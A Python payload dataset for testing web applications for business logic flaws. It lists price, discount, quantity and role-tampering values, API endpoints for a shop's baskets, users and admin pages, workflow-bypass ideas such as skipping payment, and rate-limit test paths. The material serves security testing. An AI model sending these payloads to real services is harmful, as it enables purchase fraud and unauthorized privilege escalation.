"""
Business Logic Flaws Payload Dataset
For authorized security testing only.
"""

# Price tampering: modify price/amount fields
PRICE_TAMPERING = [
    {"field": "price", "values": [0, -1, -100, 0.01, 0.001, 99999999]},
    {"field": "total", "values": [0, -1, -50, 0.01]},
    {"field": "amount", "values": [0, -1, -999, 0.001]},
    {"field": "cost", "values": [0, -1, 0.01]},
    {"field": "discount", "values": [100, 101, 200, 999, -1]},
    {"field": "coupon", "values": ["FREEBIE", "100OFF", "ADMIN", "TEST"]},
]

# Quantity manipulation
QUANTITY_TAMPERING = [
    {"field": "quantity", "values": [0, -1, -100, 999999, 0.5, 0.001]},
    {"field": "qty", "values": [0, -1, -50, 999999]},
    {"field": "count", "values": [0, -1, 999999]},
    {"field": "BasketItem.quantity", "values": [0, -1, -5, 999]},
]

# Privilege escalation: role manipulation
ROLE_TAMPERING = [
    {"field": "role", "values": ["admin", "administrator", "root", "superuser", "1", "0"]},
    {"field": "isAdmin", "values": [True, 1, "true", "yes"]},
    {"field": "is_admin", "values": [True, 1, "true"]},
    {"field": "admin", "values": [True, 1, "true"]},
    {"field": "access_level", "values": [0, 1, 99, "admin"]},
    {"field": "user_type", "values": ["admin", "staff", "manager"]},
    {"field": "permissions", "values": ["*", "all", "admin"]},
]

# Common API endpoints for business logic testing
API_ENDPOINTS = [
    # E-commerce
    "/api/BasketItems/",
    "/rest/basket/{id}/checkout",
    "/rest/basket/{id}/order",
    "/api/Orders/",
    "/api/Quantitys/",
    "/api/Deliverys/",
    # User management
    "/api/Users/",
    "/api/Users/{id}",
    "/rest/user/change-password",
    "/rest/user/whoami",
    # Feedback/reviews
    "/api/Feedbacks/",
    "/api/Complaints/",
    # Admin
    "/rest/admin/application-version",
    "/rest/admin/application-configuration",
    "/api/SecurityQuestions/",
]

# Workflow bypass: skip steps in multi-step processes
WORKFLOW_BYPASS = [
    "Skip payment step → go directly to order confirmation",
    "Change email without re-authentication",
    "Reset password without security question",
    "Access admin panel without admin role",
    "Download paid content without purchase",
]

# Rate limit test parameters
RATE_LIMIT_PATHS = [
    "/rest/user/login",
    "/rest/user/reset-password",
    "/api/Users/",
    "/rest/user/change-password",
    "/api/SecurityAnswers/",
]
RATE_LIMIT_THRESHOLD = 20  # requests to send
RATE_LIMIT_WINDOW = 5  # seconds
